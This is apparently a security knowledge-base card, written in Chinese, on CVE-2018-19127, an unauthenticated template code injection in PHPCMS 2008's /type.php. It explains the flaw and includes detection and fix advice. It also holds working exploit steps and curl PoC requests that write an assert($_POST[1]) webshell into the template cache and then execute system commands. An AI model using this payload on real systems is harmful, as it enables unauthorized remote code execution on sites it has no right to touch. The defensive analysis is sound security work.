---
id: web-php-rce-phpcms2008-type-template-tag-code-injection
title: PHPCMS 2008 /type.php 前台 template 代码注入（CVE-2018-19127）：tag_ 前缀把模板名拼进生成函数体，//../rss 路径折叠把 assert($_POST[1]) 写进 cache_template/rss.tpl.php
type: scenario
domain: web
path: web/php/rce
technique: phpcms2008-type-template-tag-compile-code-injection
tags:
- web
- php
- phpcms
- phpcms2008
- code-injection
- template-compile
- path-traversal
- webshell
- unauthenticated
cve:
- CVE-2018-19127
affected_versions: PHPCMS 2008
severity: critical
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1392
  verified_at: '2026-12-19T18:45:00+08:00'
  notes: 已对照原文核对：/type.php 的 template 参数经 template() 进入 template_compile()，tag_ 前缀触发函数体包装、//../rss 路径折叠写 cache_template/rss.tpl.php，CVE-2018-19127 编号与原文一致；原文 payload 因下划线渲染显示为 _FILE_，卡内按 PHP 语义还原为 __FILE__。dedup 仅命中自身（trigram 1.0），无明显重复；未实机复现。
url: /docs/web/php/rce/web-php-rce-phpcms2008-type-template-tag-code-injection/
draft: false
kb_aliases:
- PHPCMS 2008 type.php 代码注入
- CVE-2018-19127
- phpcms template tag_ 代码注入
- template_compile 代码注入
- tag_(){};assert($_POST[1]);{//../rss
- cache_template rss.tpl.php webshell
---

## 一句话结论

PHPCMS 2008 的 `/type.php` 把请求里的 `template` 参数原样传给 `template('phpcms', $template)` → `template_compile()`；`template_compile()` 把 `$template` **同时**拼进缓存文件路径（`TPL_CACHEPATH.$module.'_'.$template.'.tpl.php'`）和（当 `$template` 以 `tag_` 开头时）写入文件的 PHP 源码（`<?php function _tag_<module>_<template>($data, ...`）。前台未授权发送 `template=tag_(){};@unlink(__FILE__);assert($_POST[1]);{//../rss`：`tag_` 触发函数体分支，`(){}` 提前闭合函数名与参数，`assert($_POST[1]);` 成为文件里的顶层代码，`//` 注释掉后续包装代码，`//../rss` 又让路径折叠成 `data/cache_template/rss.tpl.php`——`file_put_contents` 把一句话木马写进可访问的缓存文件并随 `include` 立即生效，之后 `POST 1=<PHP代码>` 即可执行任意命令。

## 原理

- **入口（前台未授权）**：`/type.php` 中
  ```php
  if(empty($template)) $template = 'type';
  ...
  include template('phpcms', $template);
  ```
  `$template` 来自请求参数（`template`）且没有做字符过滤；`include template('phpcms', $template)` 会返回并包含编译后的模板缓存文件。
- **模板编译**：`template()`（`/include/global.func.php`）调用 `template_compile($module, $template, $istag)`，后者在 `/include/template.func.php` 中：
  ```php
  $compiledtplfile = TPL_CACHEPATH.$module.'_'.$template.'.tpl.php';
  $content = ($istag || substr($template, 0, 4) == 'tag_')
      ? '<?php function _tag_'.$module.'_'.$template.'($data, $number, $rows, $count, $page, $pages, $setting){ global $PHPCMS,...;@extract($setting);?>'.template_parse($content, 1).'<?php } ?>'
      : template_parse($content);
  $strlen = file_put_contents($compiledtplfile, $content);
  ```
  同一个 `$template` 既进了文件名，又进了要写入的 PHP 源码；只要 `substr($template, 0, 4) == 'tag_'`（或 `$istag` 为真），内容就会被包成 `function _tag_<module>_<template>(...)` 的 PHP 代码。
- **源码注入解析**：取 `$module='phpcms'`、`$template='tag_(){};@unlink(__FILE__);assert($_POST[1]);{//../rss'`，生成内容开头为
  `<?php function _tag_phpcms_tag_(){};@unlink(__FILE__);assert($_POST[1]);{//../rss($data, $number, ...){ global ...; @extract($setting); ?> ... <?php } ?>`
  PHP 解析为：`function _tag_phpcms_tag_() {}`（空函数，`(){}` 提前闭合函数名/参数/函数体）→ 顶层语句 `@unlink(__FILE__);`（可选自删）→ `assert($_POST[1]);`（PHP 5 的 assert 把字符串当 PHP 执行，`$_POST[1]` 即攻击者代码）→ `{` 开始块 → `//` 把后面 `../rss($data, ...){...` 注释掉直到换行。生成的缓存文件被 `include` 时（或再次访问该缓存文件时）`assert` 即执行。
- **路径折叠**：文件名是 `TPL_CACHEPATH.'phpcms_'.'tag_(){};@unlink(__FILE__);assert($_POST[1]);{//../rss'.'.tpl.php'`，即 `data/cache_template/phpcms_tag_(){};...;{//../rss.tpl.php`。按原文，PHP 处理该路径时把 `{//..` 这一段折叠回上一级，`//` 后的 `..` 抵消注入出来的伪目录名 `phpcms_tag_...{`，实际落盘为 `data/cache_template/rss.tpl.php`——目录固定、文件名可预测，便于后续直接访问缓存文件或就在本次 `include` 时触发。
- **为什么危害大**：整条链只需一次前台 GET（无登录、无上传），既有「代码注入」又有「路径穿越」：写入点可自选（通过 `//../<name>` 决定缓存文件名），写入内容可自选（PHP 代码直接成为模板函数体外的顶层语句），PHP 5 的 `assert` 字符串求值让 `$_POST[1]` 成为稳定的一句话木马。
- **边界**：依赖旧版 PHPCMS 2008 的 `type.php` 与 `template_compile()` 逻辑；PHP 7.2+ 起 `assert` 不再执行字符串（需改用其它 PHP 代码注入形式或直接写 `<?php ?>` 内容）；`cache_template` 目录需可写；官方修复方向是在 `type.php` 过滤 `(`、`{` 等符号（并建议升级）。

## 触发条件

- 目标运行 PHPCMS 2008，`/type.php` 可从公网访问；
- `template` 请求参数被直接赋给 `$template` 并传入 `template()`/`template_compile()`，没有白名单/字符过滤；
- `$template` 以 `tag_` 开头能进入函数体包装分支（`substr($template,0,4)=='tag_'`）；
- `data/cache_template/`（`TPL_CACHEPATH`）可写；PHP 版本为 `assert` 字符串可执行的旧版本（PHPCMS 2008 常见 PHP 5.x 环境）。

## 利用步骤

1. 确认目标为 PHPCMS 2008 且 `/type.php` 可访问（`/type.php?template=type` 等正常响应）。
2. 发送一次前台 GET，`template` 传入带 `tag_` 前缀的注入串（注意对 `{`、`}`、`;` 等做 URL 编码，`/` 是否保留按 Web 服务器解析测试）：
   `/type.php?template=tag_(){};@unlink(__FILE__);assert($_POST[1]);{//../rss`
3. 服务端 `template_compile()` 把内容写到 `data/cache_template/rss.tpl.php` 并 include：`assert($_POST[1]);` 生效（`@unlink(__FILE__)` 若保留会在本次请求后删掉缓存文件，可去掉该段让文件留存，或同一次请求就带上 POST）。
4. 之后向 `/data/cache_template/rss.tpl.php`（路径随 `TPL_CACHEPATH`）POST `1=system('id');`（或任意 PHP 代码）执行命令。
5. 若一次请求就带 POST，可直接 `curl "...type.php?template=..." -d "1=phpinfo();"` 完成验证。

## PoC

```http
GET /type.php?template=tag_()%7B%7D%3B%40unlink(__FILE__)%3Bassert(%24_POST%5B1%5D)%3B%7B//../rss HTTP/1.1
Host: target
Connection: close
```

```bash
# 一次请求同时触发编译与 assert 执行
curl -s "http://target/type.php?template=tag_()%7B%7D%3B%40unlink(__FILE__)%3Bassert(%24_POST%5B1%5D)%3B%7B//../rss" \
     -d "1=system('id');"

# 或去掉 @unlink 那段让缓存文件留存后，直接访问/请求缓存文件
curl -s "http://target/type.php?template=tag_()%7B%7D%3Bassert(%24_POST%5B1%5D)%3B%7B//../rss"
curl -s "http://target/data/cache_template/rss.tpl.php" -d "1=phpinfo();"
```

```php
// 关键生成片段（$module='phpcms'，$template 为上面的注入串）：
// <?php function _tag_phpcms_tag_(){};@unlink(__FILE__);assert($_POST[1]);{//../rss($data, $number, ...){ ... } ?>
// 缓存路径：data/cache_template/phpcms_tag_(){};@unlink(__FILE__);assert($_POST[1]);{//../rss.tpl.php
// 经 PHP 路径处理折叠后实际写入：data/cache_template/rss.tpl.php
```

## 变体与关联

- 关联：[[web-php-rce-phpcms-block-template-cache-write-include]]（PHPCMS v9 后台 block 模板内容写缓存并 include）、[[web-php-rce-phpcms-category-page-template-traversal-compile-include]]（PHPCMS v9.6.3 后台栏目 page_template 路径穿越编译并 include）——同为“可控模板名/内容进入模板编译缓存 → 写入 PHP → include 执行”，本卡是 PHPCMS 2008 前台未授权直接用 `template` 参数注入代码。
- 关联：[[web-php-framework-thinkphp-think-template-tag-content-injection-rce]]（think-template 模板内容注入写缓存 include）、[[web-php-rce-serialized-cache-file-embedded-php-tag-exec]]（缓存文件内嵌 `<?php ?>` 被解析执行）。
- 变体：`//../<name>` 可改成其它 `../` 组合与任意缓存文件名，写入位置随 `TPL_CACHEPATH`；payload 中 `assert($_POST[1])` 可换成直接拼 `<?php ... ?>` 或其它回调；`@unlink(__FILE__)` 为可选自删，去掉可保留文件重复利用。
- 边界：PHP 7.2+ 关闭字符串 assert；open_basedir/只读缓存目录/禁用 `type.php` 会阻断；修复后 `template` 过滤 `(`、`{` 等符号。

## 检测与防御

- **修复**：在 `/type.php` 对 `$template` 做严格白名单（只允许 `[a-zA-Z0-9_]`，或 `basename` 后校验不含 `(`、`)`、`{`、`}`、`;`、`/`、`.`、`$` 等），不要把用户输入送进 `template()`/`template_compile()`；PHPCMS 2008 过旧，尽快升级到受维护版本。
- **检测**：访问日志中 `/type.php` 的 `template` 参数含 `tag_` 且带 `(`、`{`、`;`、`//../`、`assert`、`$_POST`、`unlink` 等特征；`data/cache_template/` 下出现新写入的 `.tpl.php`（尤其名字含 `tag`、`rss.tpl.php`）或异常 `phpcms_tag_...` 文件；紧随其后对 `cache_template/*.tpl.php` 的 POST 访问。
- **加固**：WAF/IPS 虚拟补丁拦截 `/type.php` 的 `template` 注入特征；缓存目录设为只读或移出 Web 可写路径；PHP 升级到 assert 不执行字符串的版本；以低权限运行 Web 进程并开启 open_basedir。
